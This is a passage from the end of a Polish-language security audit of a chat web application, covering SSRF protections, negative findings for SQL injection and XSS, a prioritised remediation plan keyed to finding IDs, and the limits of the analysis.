adres musi być publiczny (`is_global`, także adres IPv4 ukryty w IPv6) albo w `OIDC_ALLOWED_NETWORKS`, połączenie do
sprawdzonego IP (DNS rebinding), bez proxy ze zmiennych środowiskowych. Testy: `tests/test_admin.py` (sekcja SSRF).

Wyniki negatywne z sekcji A05 (SQL Injection, XSS, path traversal) pozostają aktualne: SQL wyłącznie przez SQLAlchemy z parametrami,
frontend wstawia dane tylko jako tekst (`textContent`, `createTextNode`, `replaceChildren`), pliki statyczne serwuje `StaticFiles`.
Dodatkowo ciasteczko `HttpOnly` i ścisłe CSP ograniczają skutki ewentualnego przyszłego XSS.

## Plan naprawy (kolejność)

1. **A07-1** – uwierzytelnianie (SSO lub hasła + sesja), tożsamość tylko z sesji. Usuwa źródło A01-1, A01-5, A08-1 i większości scenariuszy CSWSH/DNS rebinding.
2. **A01-1** – zablokować nick `system` w `normalize_username`, flaga `protected` dla pokoi domyślnych, test regresyjny. Szybka poprawka, do zrobienia od razu.
3. **A01-2, A01-3, A01-4, A02-1** – autoryzacja odczytu i członkostwa, pokoje prywatne, kontrola `Origin` i `TrustedHostMiddleware`.
4. **A04-1, A06-1, A06-2** – TLS, rate limiting i limity rozmiarów, usunięcie blokujących wywołań z pętli zdarzeń.
5. **A09-1, A08-1** – logi audytowe i soft delete.
6. **A10-1…3, A06-3, A06-4, A03-1, A02-2, A02-3, A04-2, A05-1** – utwardzenie i higiena.

## Ograniczenia analizy

- Analiza statyczna kodu na commicie `772c89b`, uzupełniona lokalnymi PoC w `TestClient`; bez testów na wdrożonym środowisku, reverse proxy ani konfiguracji systemu.
- Nie sprawdzano znanych CVE w konkretnych wersjach zależności (brak skanera SCA w tym przeglądzie) – zalecane `pip-audit`.
- A10-2 wynika z analizy kodu i nie zostało odtworzone.
